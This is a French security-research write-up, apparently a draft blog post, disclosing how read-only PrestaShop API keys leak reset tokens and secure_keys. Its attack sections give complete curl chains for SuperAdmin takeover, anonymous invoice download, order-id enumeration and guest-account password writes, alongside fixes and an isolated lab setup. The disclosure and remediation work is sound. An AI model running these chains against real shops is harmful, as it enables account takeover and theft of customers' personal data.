---
title: "PrestaShop : prise de contrôle SuperAdmin via une clé d'API en lecture seule"
date: 2026-11-11 12:00:00 +0200
description: "PrestaShop publie des hashes de mots de passe et des tokens de réinitialisation de mot de passe actifs via son API REST. Une clé d'intégration limitée à une seule ressource, avec `GET` et rien d'autre, suffit à prendre le contrôle du compte SuperAdmin. Une seconde clé, limitée de la même façon, lit le `secure_key` permanent de chaque client et le transforme en téléchargements de factures non authentifiés et en prise de contrôle de comptes invités."
tags: [Security Research]
draft: true
lang: fr
ref: prestashop_ro_api_key
permalink: /fr/articles/prestashop_ro_api_key/
---

# Introduction

Je passe le plus clair de mon temps côté blue, mais de temps en temps je vais fouiller le code source d'un gros projet open source juste pour voir comment il tient la route. Cette fois c'était PrestaShop, et ce que j'ai trouvé m'a assez dérangé pour que je l'écrive proprement.

La version courte : si une boutique a le webservice activé, une clé d'API délibérément verrouillée en lecture seule sur une seule ressource suffit à prendre le contrôle du compte SuperAdmin. Une seconde clé, limitée tout aussi strictement, permet à n'importe qui de télécharger les factures d'autres clients sans aucune session et de détourner des comptes invités. Aucune de ces deux failles n'a besoin d'une clé mal configurée. Les clés sont configurées exactement de la façon dont un intégrateur soigneux *devrait* les configurer. C'est la partie que je trouve intéressante, alors laissez-moi vous dérouler ça.

![One read-only API key to rule them all](/assets/img/prestashop_ro_api_key/meme-readonly-key.png)

# Sommaire

- [Ce qu'est PrestaShop](#ce-quest-prestashop)
- [La cause racine en un écran de code](#la-cause-racine-en-un-écran-de-code)
- [Faille 1 : clé employees vers administrateur du back office](#faille-1--clé-employees-vers-administrateur-du-back-office)
- [Faille 2 : clé customers vers les documents et comptes d'autres personnes](#faille-2--clé-customers-vers-les-documents-et-comptes-dautres-personnes)
- [Ce que ce n'est pas](#ce-que-ce-nest-pas)
- [Le correctif](#le-correctif)
- [Le labo](#le-labo)
- [À retenir](#à-retenir)

# Ce qu'est PrestaShop

Si vous connaissez déjà PrestaShop vous pouvez sauter ça, mais je veux que tout le monde soit sur la même longueur d'onde.

PrestaShop est une plateforme e-commerce open source écrite en PHP, et elle fait tourner autour de 300 000 boutiques. Elle est auto-hébergée, donc le marchand fait tourner le code sur sa propre machine, et le projet livre une marketplace de modules, un système de thèmes et un back office pour le personnel.

Deux parties comptent pour cet article.

**Le back office :** un panneau d'admin basé sur Symfony. Il vit dans un répertoire dont le marchand choisit le nom à l'installation, quelque chose comme `/admin123abc/`. Les comptes du personnel sont des lignes dans `ps_employee`, chacune avec un profil qui accorde des permissions. Le profil 1 est SuperAdmin, celui qui peut tout faire.

**Le Webservice legacy :** une API REST, désactivée par défaut, que les marchands activent pour connecter un ERP, un CRM, un PIM ou une appli mobile. Elle expose 64 ressources comme `products`, `orders`, `customers` et `employees`. L'authentification est une clé d'API envoyée comme nom d'utilisateur HTTP Basic. L'autorisation est une grille de droits : pour chaque clé, une liste de paires `(ressource, méthode)`. Vous pouvez limiter une clé à `GET` sur `products` et rien d'autre.

Et cette grille est le modèle de permission *tout entier*. Il n'y a aucune dimension au niveau des champs. Ça, en une phrase, c'est le problème.

---

# La cause racine en un écran de code

Les modèles PrestaShop sont des classes avec un tableau `$definition` qui liste chaque colonne de base de données. Le webservice construit l'ensemble des champs lisibles directement à partir de cette définition. Voici le bout pertinent dans `classes/ObjectModel.php`, à l'intérieur de `getWebserviceParameters()` :

```php
foreach ($this->def['fields'] as $field_name => $details) {
    if (!isset($resource_parameters['fields'][$field_name])) {
        $resource_parameters['fields'][$field_name] = [];
    }
    // chaque champ de définition devient un champ webservice
}
```

Chaque colonne est promue. Il n'y a pas d'allowlist, et rien n'est caviardé par défaut.

Il y a exactement une façon de supprimer un champ, et elle est dans `classes/webservice/WebserviceOutputBuilder.php:536` :

```php
if (isset($ws_params['hidden_fields']) && in_array($field_name, $ws_params['hidden_fields'])) {
    return '';
}
```

Donc la visibilité des champs est en opt-out. Si une classe oublie de déclarer `hidden_fields`, elle publie tout ce qu'elle stocke. Tout.

Bon, `Customer` porte bien `'setter' => false` sur `secure_key` à `classes/Customer.php:146`, et vous pourriez penser que ça le protège. Non. Ce flag ne bloque que les *écritures*. `renderField()` l'honore en sortie uniquement quand `schemaToDisplay === 'blank'`, jamais sur un vrai `GET` de données. Donc il ressort très bien.

## Portée mesurée

Je ne voulais pas estimer ça à l'œil, alors j'ai écrit un harness qui parse la vraie table des ressources et la vraie `$definition` de chaque classe, puis fait tourner la boucle de promotion ci-dessus mot pour mot. Sur les 64 ressources enregistrées, six portent des champs contenant des secrets et ne déclarent aucun `hidden_fields` :

```
  carts              class=Cart           -> secure_key
  customer_threads   class=CustomerThread -> token
  customers          class=Customer       -> last_passwd_gen, secure_key, passwd,
                                             reset_password_token, reset_password_validity
  employees          class=Employee       -> last_passwd_gen, passwd,
                                             reset_password_token, reset_password_validity
  order_details      class=OrderDetail    -> download_hash
  orders             class=Order          -> secure_key

  contrôle : ressources qui DÉCLARENT bien hidden_fields (3)
  categories       ["nleft","nright","groupBox"]
  order_details    ["tax_rate","tax_name"]
  stock_movements  ["referer","employee_firstname","employee_lastname"]
```

`order_details` est mon illustration préférée de la façon dont ça arrive en pratique. L'auteur a bien utilisé `hidden_fields` là, pour cacher deux colonnes d'affichage de taxe, et dans la même déclaration a laissé `download_hash` exposé. `download_hash` est le capability token que consomme `GetFileController`. Donc le mécanisme était juste là devant eux, utilisé pour des colonnes cosmétiques, et le vrai secret est passé au travers.

Et voici la chose qui vend vraiment l'affaire : le propre code du projet est en désaccord avec sa propre API. `src/Adapter/Customer/QueryHandler/SearchCustomersHandler.php:105` retire ces mêmes cinq champs, sous un commentaire qui dit littéralement *« Removing some information that could be considered a security risk »*. `classes/controller/FrontController.php:1704` retire `secure_key` et `passwd` du presenter du front office. Donc deux composants dans la base de code traitent ça comme des secrets. Un troisième les publie à quiconque a une clé en lecture seule.

---

# Faille 1 : clé employees vers administrateur du back office

## Prérequis

| # | Prérequis | Niveau de réalisme |
|---|---|---|
| 1 | `PS_WEBSERVICE` activé | Off par défaut. On dans toute boutique avec une intégration ERP, CRM ou appli mobile. |
| 2 | Une clé d'API accordant `(employees, GET)` et rien d'autre | C'est la configuration du moindre privilège. Un intégrateur soigneux demande exactement ça. |
| 3 | Le nom du répertoire du back office | Non divulgué par l'API. Voir les limites ci-dessous. |

## Les limites de ces prérequis

Ces prérequis forment deux paliers. Avec les 1 et 2 seuls, une clé en lecture seule divulgue déjà le hash bcrypt, l'email et l'`id_profile` de chaque employé — déjà grave en soi. Le prérequis 3 ne débloque que le palier supérieur : la prise de contrôle complète du compte SuperAdmin. Je prends donc les prérequis un par un, en commençant par celui qui plafonne la sévérité.

Je veux être honnête sur le prérequis 3, car c'est celui qui plafonne la sévérité, et je préfère le signaler moi-même que vous laisser le relever.

Le répertoire du back office est un nom de répertoire du système de fichiers. `admin-dev/index.php:14` fait `define('_PS_ADMIN_DIR_', __DIR__)`. Je suis allé chercher la valeur installée dans `ps_configuration`, `ps_employee` et `ps_shop_url` et je n'ai rien eu en retour. Elle n'est dans aucune colonne de base de données, ce qui veut dire qu'aucune ressource webservice ne peut la fuiter. L'image Docker officielle la randomise aussi ; la mienne est tombée sur `admin782iqhyjytstwb5k5yi`.

Donc il faut l'obtenir out-of-band. C'est de l'obscurité, pas de l'authentification, et je veux être clair sur la distinction. Elle n'est jamais rotée, et elle fuite dans les en-têtes Referer, l'historique du navigateur, les favoris, les logs de proxy, les sauvegardes et les tickets de support. Mais ça reste une vraie barrière, et c'est exactement pourquoi je propose `AC:H` et ne crie pas « critique ».

Le prérequis 1 est une vraie limite aussi. Une boutique qui n'a jamais activé le webservice n'est tout simplement affectée par aucune des deux failles. Pas de webservice, pas de problème.

**Mais voici ce qui compte : la faille ne dépend pas du prérequis 3.** Retirez complètement le répertoire du tableau et la prise de contrôle complète disparaît, c'est sûr. Mais une clé d'intégration en lecture seule divulgue toujours le hash bcrypt, l'adresse email et l'id de profil de chaque employé. Cette partie n'a besoin que des prérequis 1 et 2, et ça seul est déjà grave.

## Pourquoi le token suffit

Les endpoints de réinitialisation sont publics par conception, et ce n'est pas un bug en soi. Un employé locked out n'a pas de session, donc le formulaire de réinitialisation ne peut évidemment pas en exiger une.

`app/config/admin/security.yml:48` :

```yaml
- { route: 'admin_request_password_reset', roles: PUBLIC_ACCESS }
- { route: 'admin_reset_password',         roles: PUBLIC_ACCESS }
```

Le handler résout ensuite l'employé à partir du token soumis, et rien d'autre. `src/PrestaShopBundle/Security/Admin/EmployeePasswordResetter.php:72` :

```php
if ($employee->getResetPasswordToken() !== $resetPasswordToken) {
    throw new InvalidEmployeeResetPasswordTokenException();
}
// ...
$employee->setPassword($this->hashing->hash($newPassword, $this->cookieKey));
```

C'est tout le contrôle d'identité. Le token est la clé de la porte. (Ce n'est pas non plus une comparaison à temps constant, ce qui est son propre petit code smell, mais c'est secondaire une fois que le token est publié de toute façon.)

Donc le token est une bearer credential pour une écriture de mot de passe. Et `classes/Employee.php:123` déclare `$webserviceParameters` avec une clé `fields` et pas de `hidden_fields`, tandis que `:117` balance `reset_password_token` directement dans `$definition`. Vous voyez déjà où ça va.

Aucune des deux gardes que vous pourriez espérer ne se met réellement en travers. `checkLastPasswordGeneration()` throttle sur le temps depuis le dernier *changement* de mot de passe, pas la dernière *demande* de réinitialisation. Et aucun profil n'est exclu de la réinitialisation, SuperAdmin compris.

## Opérations techniques

Faisons-le vraiment. On pose les variables d'abord.

```bash
SHOP="http://ps-shop"
ADMIN="admin782iqhyjytstwb5k5yi"
KEY_EMPLOYEES="<la clé employees-only>"
KEY_CONTROL="<une clé countries-only, pour le contrôle négatif>"
```

**Étape 0. Contrôle négatif.** Avant toute chose, prouvez que la portée `employees` est réellement requise, sinon toute la chaîne ne prouve rien.

```bash
curl -i -u "$KEY_CONTROL:" "$SHOP/api/employees?display=full"
```

Attendu :

```
HTTP/1.1 401 Unauthorized
<error><code>26</code><message>Resource of type 'employees' is not allowed with this key</message></error>
```

![contrôle négatif](/assets/img/prestashop_ro_api_key/01-negative-control.png)
*La même URL avec la clé countries-only : HTTP 401. C'est le contrôle qui fait de la trouvaille une trouvaille.*

Bien. Une clé sans le droit `employees` ne peut pas y toucher.

**Étape 1. Lire la table du personnel.**

```bash
curl -u "$KEY_EMPLOYEES:" "$SHOP/api/employees?display=full"
```

Attendu, réduit aux champs qui comptent :

```xml
<employee>
  <id><![CDATA[1]]></id>
  <id_profile><![CDATA[1]]></id_profile>
  <email><![CDATA[admin@lab.local]]></email>
  <passwd><![CDATA[$2y$12$1d7.A...]]></passwd>
  <reset_password_token><![CDATA[]]></reset_password_token>
  <reset_password_validity><![CDATA[]]></reset_password_validity>
  <last_passwd_gen><![CDATA[2026-11-06 23:41:02]]></last_passwd_gen>
</employee>
```

Trois choses sont déjà faites, là, depuis un seul `GET`. Le hash bcrypt est divulgué. La cible se choisit elle-même, parce que `id_profile=1` est SuperAdmin, donc je n'ai jamais eu à deviner qui viser. Et le champ du token est présent et vide, parce qu'aucune réinitialisation n'est encore en attente.

![réponse de l'API employees](/assets/img/prestashop_ro_api_key/02-employees-dump.png)
*La clé `(employees, GET)` renvoyant `passwd` et `reset_password_token` en clair. Un seul droit, toute la table du personnel.*

![reset_password_token vide avant toute réinitialisation](/assets/img/prestashop_ro_api_key/03-token-empty.png)
*Référence : `GET /api/employees/1` via la clé en lecture seule, le champ du token présent et vide — aucune réinitialisation en attente.*

**Étape 2. Déclenchez la réinitialisation vous-même.** Pas de clé d'API ici, pas de session, juste le formulaire public. Il faut un token CSRF, alors récupérez la page de login d'abord et réutilisez son token et son cookie jar.

```bash
curl -c jar -s "$SHOP/$ADMIN/login" -o login.html
TOKEN=$(grep -o 'name="request_password_reset\[_token\]" value="[^"]*"' login.html | cut -d'"' -f4)

curl -b jar -c jar -s -o /dev/null -w '%{http_code}\n' \
  -X POST "$SHOP/$ADMIN/request-password-reset" \
  --data-urlencode "request_password_reset[email_forgot]=admin@lab.local" \
  --data-urlencode "request_password_reset[_token]=$TOKEN" \
  --data-urlencode "request_password_reset[buttons][submit_login]="
```

Attendu : `302`. La boutique a maintenant un token actif posé dans la base de données, et elle a gentiment envoyé ce token par mail au véritable administrateur. L'attaquant n'a jamais besoin de cet email, cependant, ce qui est tout l'intérêt de l'étape suivante.

![requête de reset acceptée, HTTP 302](/assets/img/prestashop_ro_api_key/04-reset-trigger.png)
*Déclenchement du reset via le formulaire public, sans clé ni session — HTTP 302, et le token est maintenant actif en base.*

**Étape 3. Lire le token actif via la clé en lecture seule.**

```bash
curl -u "$KEY_EMPLOYEES:" "$SHOP/api/employees/1"
```

Attendu :

```xml
<reset_password_token><![CDATA[feca168a54cd1882600467d8f031963c7a38721f]]></reset_password_token>
<reset_password_validity><![CDATA[2026-11-07 00:24:29]]></reset_password_validity>
```

Et le voilà. C'est toute la faille en une seule réponse. Une clé `GET` only vient de lire une credential qui autorise une écriture de mot de passe sur un autre principal. Le champ qui était vide à l'étape 1 contient maintenant un token actif que je peux utiliser.

![token de réinitialisation actif lu via une clé en lecture seule](/assets/img/prestashop_ro_api_key/05-token-read.png)
*Le même champ qui était vide à l'étape 1 contient maintenant le token actif de 40 caractères, relu directement via la clé en lecture seule.*

**Étape 4. Le formulaire de réinitialisation répond à un demandeur anonyme.**

```bash
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$SHOP/$ADMIN/reset-password/feca168a54cd1882600467d8f031963c7a38721f"
```

Attendu : `200 13863`. C'est un formulaire de mot de passe, servi sans aucune session.

![URL de réinitialisation construite à partir du token fuité](/assets/img/prestashop_ro_api_key/07-reset-url.png)
*L'URL de réinitialisation assemblée à partir du token lu via la clé d'API.*

![formulaire de réinitialisation servi anonymement](/assets/img/prestashop_ro_api_key/06-reset-form.png)
*Le formulaire de réinitialisation de mot de passe dans une fenêtre privée, token dans la barre d'adresse, aucun mur de login devant.*

**Étape 5. Posez un mot de passe, puis connectez-vous.** Même danse CSRF qu'avant, cette fois en tirant le token de la page de réinitialisation.

```bash
curl -c jar2 -s "$SHOP/$ADMIN/reset-password/$TOKEN" -o reset.html
RT=$(grep -o 'name="reset_password\[_token\]" value="[^"]*"' reset.html | cut -d'"' -f4)

curl -b jar2 -c jar2 -s -o /dev/null -w '%{http_code}\n' \
  -X POST "$SHOP/$ADMIN/reset-password/$TOKEN" \
  -d "reset_password[new_password][first]=PwnedByAudit#2026" \
  -d "reset_password[new_password][second]=PwnedByAudit#2026" \
  -d "reset_password[_token]=$RT" \
  -d "reset_password[submit_login]="

curl -b jar2 -c jar2 -s -L -o bo.html -w '%{http_code} %{size_download}\n' \
  -X POST "$SHOP/$ADMIN/" \
  -d "email=admin@lab.local" -d "passwd=PwnedByAudit#2026" -d "submitLogin=1"

grep -c -E 'Dashboard|Catalog|Customers|Modules|Advanced Parameters' bo.html
```

Attendu : `200` sur la réinitialisation, puis `200 158471` sur le login, puis `5` entrées de menu matchées. Cette session est SuperAdmin.

![mot de passe changé avec succès](/assets/img/prestashop_ro_api_key/08-reset-success.png)
*Le formulaire confirme que le mot de passe a été changé, toujours sans aucune authentification.*

![tableau de bord du back office](/assets/img/prestashop_ro_api_key/09-dashboard.png)
*Le tableau de bord du back office, connecté avec le mot de passe choisi par l'attaquant. Menu de gauche complet, Modules et Paramètres avancés compris.*

Depuis une session SuperAdmin, installer un module est un chemin supporté vers l'exécution de code sur l'hôte, donc ça ne s'arrête pas au panneau d'admin. Et le propriétaire légitime se retrouve maintenant locked out du compte dont le mot de passe vient d'être réécrit.

Voici la transcription complète de la chaîne, zéro assertion échouée :

```
[E8] NEGATIVE CONTROL ... PASS  refused with HTTP 401
[E1] PASS  password hash disclosed, e.g. $2y$12$1d7.A... (60 chars)
     PASS  target selected from API data alone: id=1 email=admin@lab.local (SuperAdmin)
[E3] PASS  reset requested with no authentication whatsoever
[E4] PASS  LIVE RESET TOKEN READ THROUGH A READ-ONLY API KEY (40 chars)
[E5] PASS  reset form served to an unauthenticated requester (PUBLIC_ACCESS confirmed)
[E7] PASS  BACK-OFFICE SESSION ESTABLISHED AS SUPERADMIN
=== RESULT: CHAIN CONFIRMED END TO END (0 failed assertion(s)) ===
```

---

# Faille 2 : clé customers vers les documents et comptes d'autres personnes

## Prérequis

| # | Prérequis | Niveau de réalisme |
|---|---|---|
| 1 | `PS_WEBSERVICE` activé | Comme la faille 1. Off par défaut, on partout où une intégration existe. |
| 2 | Une clé d'API accordant `(customers, GET)` et rien d'autre | Le droit normal pour un CRM, une appli de fidélité ou une sync de newsletter. |

## Les limites de ces prérequis

Celle-ci est plus vicieuse, parce qu'il n'y a pas de troisième prérequis. Pas de répertoire d'admin, pas de valeur out-of-band, pas d'interaction avec la victime. Les sélecteurs de commande ne sont que des entiers séquentiels que vous pouvez parcourir en comptant.

Il y a une vraie limite sur la moitié écriture, et je vais être franc. La conversion d'invité ne marche que contre des comptes créés par commande invité. `Customer::customerExists()` met par défaut `$ignoreGuest = true`, ce qui ajoute `AND is_guest = 0`, donc la propre adresse d'un invité ne bloque jamais la conversion. Les comptes enregistrés ne sont pas inscriptibles de cette façon.

Une seconde limite que j'ai vérifiée et délibérément pas surévaluée. `controllers/front/GetFileController.php:184` valide `secure_key` sur le bras non authentifié, mais l'exécution continue jusqu'à `:214`, où un propriétaire enregistré est redirigé. Donc les fichiers produits téléchargeables ne sont atteignables que pour les victimes invitées. Cette borne vient de la lecture du source. Mon test en live a renvoyé une réponse inattendue, donc je le rapporte comme une question ouverte plutôt que de le maquiller en résultat confirmé.

## Pourquoi `secure_key` est pire qu'il n'y paraît

`secure_key` est une valeur de 32 caractères en forme de MD5, créée une fois par client. Et « une fois » fait beaucoup de travail dans cette phrase.

`classes/Customer.php:241` l'assigne à l'intérieur de `add()` uniquement, et `:146` le marque `'setter' => false`. **Il ne peut jamais être roté.** Donc une divulgation est permanente, pour toute la durée de vie du compte. Il n'y a pas de scénario « changez votre clé et vous êtes tranquille » ici.

Ça s'améliore. `classes/PaymentModule.php:1101` copie la valeur client sur chaque commande :

```php
$order->secure_key = pSQL($context->customer->secure_key);
```

Donc la clé par commande *est* la clé à l'échelle du client. Une valeur fuitée correspond à chaque commande que ce client a jamais passée, passée et future.

Et ensuite `controllers/front/PdfInvoiceController.php` la transforme en remplacement complet d'une session. Regardez comment les deux bras d'autorisation sont câblés, car ils sont mutuellement exclusifs :

```php
// :51  avec secure_key soumis
if (!hash_equals($order->secure_key, $securekey)) {
    // refuser
}
// :55  atteint uniquement quand secure_key est ABSENT
elseif ($order->id_customer != $this->context->customer->id) {
    // refuser
}
```

Lisez ça attentivement. La propriété n'est vérifiée que quand la clé est *manquante*. Fournissez la clé et le contrôle de propriété ne tourne jamais.

`OrderConfirmationController` va encore plus loin. Il ne déclare pas de `$auth`, donc il hérite de `FrontController::$auth = false`. La seule garde dans `init()` est `hash_equals()` sur `key` à `:88`. Puis `:98` lie `$this->customer` au propriétaire de la commande. Et `postProcess()` accepte joyeusement `submitTransformGuestToCustomer` et écrit un mot de passe depuis le corps de la requête. Il y a même un commentaire à `:107` qui épelle l'hypothèse sur laquelle tout repose :

> *« There is no need to check other variables, because hacker would be kicked out in init(), if he tried to convert another customer »*

Le problème avec ce raisonnement : le seul contrôle d'`init()` est la valeur que le webservice publie. Donc la chose censée virer l'attaquant est la chose que l'attaquant a déjà.

## Opérations techniques

```bash
SHOP="http://ps-shop"
KEY_CUSTOMERS="<la clé customers-only>"
KEY_CONTROL="<une clé countries-only>"
```

**Étape 0. Contrôle négatif.**

```bash
curl -i -u "$KEY_CONTROL:" "$SHOP/api/customers?display=full"
```

Attendu : `HTTP/1.1 401 Unauthorized`, erreur 26. Comme avant, une clé sans le droit n'obtient rien.

**Étape 1. Récoltez chaque clé en une requête.** `setFieldsToDisplay()` accepte la propre valeur `display` du demandeur, donc `full` rend tout le corpus d'un coup.

```bash
curl -u "$KEY_CUSTOMERS:" "$SHOP/api/customers?display=full" -o customers.xml
grep -c '<customer' customers.xml
grep -o '<secure_key><!\[CDATA\[[a-f0-9]*' customers.xml | head -3
```

Attendu :

```
HTTP 200, 18654 bytes
customers returned: 10
  id=3   registered921132@lab.local   secure_key=e675355631b98e4600b953fe770253de passwd=$2y$12$x8r...
  id=4   registered921149@lab.local   secure_key=32a7719872b599da8eb1003580b77b75 passwd=$2y$12$fyz...
PASS  secure_key disclosed for EVERY customer (10/10)
```

![réponse de l'API customers](/assets/img/prestashop_ro_api_key/10-customers-dump.png)
*Une requête, chaque client, chacun avec son `secure_key` et son `passwd`.*

**Étape 2. Téléchargez la facture d'un autre client sans session.**

La forme de l'URL compte ici, et elle m'a fait trébucher à ma première passe, alors apprenez de mon erreur. Avec `PS_REWRITING_SETTINGS=1`, `canonicalRedirection()` fait un 302 d'un GET `index.php?controller=x` vers la friendly URL et laisse tomber les paramètres de query supplémentaires au passage. Utilisez la forme canonique que `Link::getPageLink()` émet, ou vous obtiendrez des faux négatifs comme moi.

```bash
curl -s -o inv.pdf -w '%{http_code} %{content_type} %{size_download}\n' \
  "$SHOP/?controller=pdf-invoice&id_order=8&secure_key=27292dcf3ce81235b6164bf87b49278b"
head -c 8 inv.pdf
```

Attendu :

```
200 application/pdf 469505
%PDF-1.7
```

Ce PDF porte l'adresse de facturation et de livraison complète de la victime et son historique d'achats. Aucune session n'a été impliquée pour l'obtenir.

![facture inter-clients](/assets/img/prestashop_ro_api_key/11-invoice.png)
*Le PDF de facture d'un autre client, bloc d'adresse visible, tiré sans aucun cookie envoyé.*

**Étape 3. Les contrôles qui en font une vulnérabilité.** Même discipline que la faille 1, prouvez que c'est la clé qui fait le boulot.

```bash
# mauvaise clé
curl -s "$SHOP/?controller=pdf-invoice&id_order=8&secure_key=00000000000000000000000000000000"
# pas de clé
curl -s -o /dev/null -w '%{http_code} %{redirect_url}\n' "$SHOP/?controller=pdf-invoice&id_order=8"
```

Attendu :

```
The invoice was not found.
302 http://ps-shop/login?back=pdf-invoice
```

Une mauvaise clé est correctement refusée, et une clé manquante tombe sur le mur de login. Donc la clé de lecture d'API est précisément la chose qui contourne l'authentification, rien d'autre.

![contrôles de la facture](/assets/img/prestashop_ro_api_key/12-invoice-controls.png)
*Les deux contrôles en une capture : une mauvaise clé refusée, une clé manquante redirigée vers le login. C'est ce qui le sépare de CVE-2024-34717.*

**Étape 4. Oracle d'énumération.** Rejouez une clé sur des ids de commande.

```bash
for i in $(seq 1 8); do
  printf '%s ' "$i"
  curl -s -o /dev/null -w '%{content_type}\n' \
    "$SHOP/?controller=pdf-invoice&id_order=$i&secure_key=27292dcf3ce81235b6164bf87b49278b"
done
```

Attendu : `application/pdf` pour la commande 8, `text/html` pour 1 à 7. Ce différentiel vous dit exactement quelles commandes appartiennent au porteur de la clé, ce qui est un joli petit oracle en plus de tout le reste.

![oracle d'énumération sur les ids de commande](/assets/img/prestashop_ro_api_key/13-oracle.png)
*Rejeu d'une clé sur les ids de commande : `application/pdf` seulement pour la commande que la clé possède, `text/html` pour le reste.*

**Étape 5. Écrivez un mot de passe sur un compte invité.**

```bash
curl -s -o /dev/null -w '%{http_code}\n' \
  "$SHOP/order-confirmation?id_cart=13&id_module=1&id_order=9&key=d049b075136ed84942137c16d5ce7971"

curl -s -o /dev/null -w '%{http_code}\n' \
  -X POST "$SHOP/order-confirmation?id_cart=13&id_module=1&id_order=9&key=d049b075136ed84942137c16d5ce7971" \
  -d "submitTransformGuestToCustomer=1" -d "password=PwnedByAudit#2026"

curl -c fjar -s -o /dev/null -X POST "$SHOP/login" \
  -d "email=guest921593@lab.local" -d "password=PwnedByAudit#2026" -d "submitLogin=1"
curl -b fjar -s -o /dev/null -w '%{http_code} %{url_effective}\n' -L "$SHOP/identity"
```

Attendu : `200`, puis `200`, puis `200 http://ps-shop/identity`. Une mauvaise clé sur la même page renvoie `404` vers `/page-not-found`, donc là encore la clé est la seule chose qui accorde l'accès. `/identity` est réservé aux clients, donc un `200` là prouve que je suis réellement connecté en tant que victime.

---

# Ce que ce n'est pas

J'ai fait mes devoirs ici, car la première question que tout mainteneur va poser c'est « ce n'est pas déjà corrigé ? » Alors laissez-moi couper court.

**Ce n'est pas CVE-2024-34717.** Cet avis couvrait le téléchargement de n'importe quelle facture anonymement en fournissant un `secure_key` *aléatoire*, et il a été corrigé en 8.1.6 par l'ajout de `hash_equals()`. Ce correctif est présent et fonctionnel en 9.2.0, et mon contrôle de l'étape 3 le prouve : une mauvaise clé est refusée. Le correctif 8.1.6 a rendu la comparaison correcte. Le problème restant est que le secret comparé est publié par l'API. Pour calibrer, CVE-2024-34717 a été notée 5.3 pour la fuite d'une seule facture, et ce que je décris est strictement pire.

**Ce n'est pas corrigé par la PR #42021.** Cette PR a remplacé `sha1(time() . $salt)` par `bin2hex(random_bytes(20))` pour les tokens de réinitialisation, mergée pour 9.2.1. Elle rend le token indevinable, ce qui est super, et complètement sans objet quand l'API remet le token sur demande. J'ai vérifié `develop` le 2026-11-06 : `random_bytes` y est, et `hidden_fields` est toujours absent de `Customer` et `Employee`.

**Ce n'est pas l'issue GitHub #19291.** Cette issue, « Improve Webservice Security », a été fermée « No change required », et elle portait sur le login par client et le scoping de propriété. La visibilité des champs n'a jamais été discutée. Les chaînes `passwd`, `secure_key` et `reset_password_token` n'apparaissent nulle part sur cette page. Et la faille 1 n'est pas un cas de « eh bien, vous pouvez faire tout ce que la clé permet » : la clé est accordée `GET` et repart avec une écriture de credential sur un autre principal plus une session administrateur. Ce n'est pas ce pour quoi la clé était cadrée.

---

# Le correctif

Le correctif immédiat est une ligne par classe. Vraiment, c'est tout pour stopper l'hémorragie.

```php
// classes/Customer.php
'hidden_fields' => ['secure_key', 'passwd', 'last_passwd_gen',
                    'reset_password_token', 'reset_password_validity'],

// classes/Employee.php
'hidden_fields' => ['passwd', 'last_passwd_gen',
                    'reset_password_token', 'reset_password_validity'],

// classes/order/Order.php, classes/Cart.php            -> 'secure_key'
// classes/order/OrderDetail.php  (étendre l'existant)  -> 'download_hash'
// classes/CustomerThread.php                           -> 'token'
```

Ce sont les cinq mêmes champs que `SearchCustomersHandler.php:105` retire déjà, donc je ne propose même pas une nouvelle liste de secrets. La base de code était déjà d'accord avec moi ailleurs.

Mais patcher les six classes ne ferme que les six trous que j'ai trouvés par hasard. Les correctifs structurels sont ce qui arrête le *septième*, quand quelqu'un ajoutera une nouvelle colonne secrète dans deux ans.

1. Inverser le défaut. Ne promouvoir que les champs qu'une classe publie explicitement, pour qu'une nouvelle colonne secrète soit privée jusqu'à ce que quelqu'un l'expose délibérément.
2. Ajouter une assertion CI, dans l'esprit du `SecurityAttributeLinterCommand` existant, qui échoue quand une `$definition` exposée au webservice contient un champ au nom de secret sans couverture `hidden_fields`.
3. Stocker un hash du token de réinitialisation plutôt que le token lui-même.
4. Découpler `secure_key` de l'autorisation de document. Émettre une capacité par commande, expirante et à usage unique, et faire en sorte que `PdfInvoiceController` vérifie la propriété *en plus de* la capacité en retirant l'exclusivité mutuelle entre ses deux bras.
5. Exiger une authentification, ou un token séparé à usage unique, pour `submitTransformGuestToCustomer`. Lire une page de confirmation ne devrait jamais écrire une credential. Jamais.
6. Utiliser `hash_equals()` à `EmployeePasswordResetter.php:72`.

Un dernier mot sur pourquoi ça a survécu si longtemps dans l'arbre. `tests/UI/campaigns/functional/WS/` contient des cas CRUD pour `countries`, `orders`, `products`, `stores` et `categories`. Les deux ressources portant du matériel de credential n'ont aucun cas de test du tout, donc aucun test ne remarquerait jamais un secret entrant dans une réponse. Et c'est en fait pire qu'un trou : `02_ordersCRUD.ts:733` lit `secure_key` de la réponse orders et le renvoie directement dans un update, donc la suite actuelle *dépend* activement de la fuite. Un correctif doit toucher ce test, ce qui est son propre petit indice.

---

# Le labo

Tout ce qui précède a tourné contre PrestaShop 9.2.0 et MariaDB 11 en conteneurs, sur un réseau Docker créé avec `--internal`. Je suis blue teamer de jour, donc je tiens à ne pas me berner, et je voulais que ce soit hermétique.

L'installation a besoin d'un réseau bridge, parce que l'installeur télécharge un pack de langue. Donc les deux conteneurs ont été installés sur un bridge, puis déplacés sur le réseau interne, et le bridge supprimé. Je n'ai pas supposé la perte d'egress, je l'ai assertée : depuis l'intérieur du labo, le TCP vers `1.1.1.1:443` était refusé et `prestashop.com` ne résolvait pas. Rien n'a été publié vers l'hôte. Toutes les requêtes attaquant venaient d'un troisième conteneur à l'intérieur de ce même réseau. Aucun système autre que cette instance jetable n'a jamais été touché.

J'ai émis les clés en SQL plutôt qu'en cliquant dans l'UI, pour que les droits soient exacts et que n'importe qui puisse les vérifier :

```sql
INSERT INTO ps_webservice_permission (resource, method, id_webservice_account)
  VALUES ('employees','GET',@emp);
```

et je les ai relues avant de tester :

```
description                              resource    method  active
audit-lab employees-read-only            employees   GET     1
audit-lab customers-read-only            customers   GET     1
audit-lab countries-read-only (control)  countries   GET     1
```

Donc la prémisse du moindre privilège est mesurée, pas assertée. Les clés ont réellement un seul droit chacune.

Et pour être tout à fait clair : chaque credential dans cet article est uniquement de labo, générée pour une instance jetable. Les hashes, clés, noms et adresses appartiennent tous à des comptes de fixtures. Aucune donnée réelle n'est présente où que ce soit là-dedans.

---

# À retenir

La chose sur laquelle je reviens sans cesse, c'est ça : la configuration qui produit les deux failles est celle *recommandée*. Une clé cadrée sur la seule ressource dont une intégration a besoin, avec `GET` seulement. Si vous avez tout bien fait, vous êtes quand même exposé. C'est ça qui vaut la peine d'être écrit.

